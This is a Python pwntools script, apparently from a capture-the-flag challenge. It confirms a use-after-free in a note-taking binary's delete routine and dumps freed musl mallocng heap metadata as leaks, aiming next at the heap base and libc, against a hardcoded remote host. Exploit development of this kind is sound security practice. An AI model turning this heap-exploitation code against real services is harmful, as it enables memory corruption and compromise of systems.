#!/usr/bin/env python3
# muscle_memory harness — menu wrappers + UAF leak probe.
# Bug: delete() frees data+struct but never NULLs notes[idx] -> dangling -> UAF/double-free.
# musl mallocng. PIE/NX/canary on. Goal of THIS script: confirm the primitive and dump leaks.
#
#   pip install pwntools
#   python3 mm.py                 # -> remote 20.127.195.117 33019 (default)
#   python3 mm.py ./muscle_memory # -> local (needs musl loader)
from pwn import *
import sys

context.update(arch="amd64", os="linux")
context.log_level = "info"

HOST, PORT = "20.127.195.117", 33019
if len(sys.argv) == 2:              # local file path
    io = process([sys.argv[1]])
elif len(sys.argv) >= 3:
    io = remote(sys.argv[1], int(sys.argv[2]))
else:
    io = remote(HOST, PORT)

def menu(n):
    io.recvuntil(b"> ")
    io.sendline(str(n).encode())

def create(idx):
    menu(1); io.recvuntil(b"index: "); io.sendline(str(idx).encode())
    return io.recvline()            # "created" / "bad index"

def edit(idx, data, size=None):
    menu(2); io.recvuntil(b"index: "); io.sendline(str(idx).encode())
    r = io.recvuntil(b": ")         # "size: " (fresh) or "data: " (already has data)
    if b"size" in r:
        io.sendline(str(size if size is not None else len(data)).encode())
        io.recvuntil(b"data: ")
    io.send(data)
    return io.recvline()            # "saved"

def view(idx):
    menu(3); io.recvuntil(b"index: "); io.sendline(str(idx).encode())
    # view does write(1, data, size) with NO prompt, then the next menu banner prints.
    raw = io.recvuntil(b"== muscle-memory ==", drop=True)
    return raw                      # leaked bytes (may be empty / "bad index\n")

def delete(idx):
    menu(4); io.recvuntil(b"index: "); io.sendline(str(idx).encode())
    return io.recvline()            # "deleted"

# ---------- UAF leak probe over a few size classes ----------
# For each class: make a note, give it data, free it, then view the dangling handle.
# In mallocng the freed slot's header/metadata (offset-to-group) sits at the start;
# we dump it raw so we can work out heap base and reach libc from there.
for sz in (0x10, 0x20, 0x40, 0x80, 0x100):
    create(0)
    edit(0, b"B" * sz, size=sz)
    delete(0)                       # frees data then struct; notes[0] still points at freed struct
    leak = view(0)                  # UAF read of the freed struct {data,size}
    log.info("size 0x%03x -> %d bytes leaked", sz, len(leak))
    if leak:
        print(hexdump(leak[:64]))
        # the struct is {void* data; size_t size}; show them as qwords if present
        if len(leak) >= 16:
            d, s = u64(leak[:8].ljust(8, b"\0")), u64(leak[8:16].ljust(8, b"\0"))
            log.info("   as struct -> data=%#x  size=%#x", d, s)
    # clean slate for next class (best-effort; dangling handle remains)
    try: delete(0)
    except Exception: pass

io.interactive()   # drop to manual so you can poke further
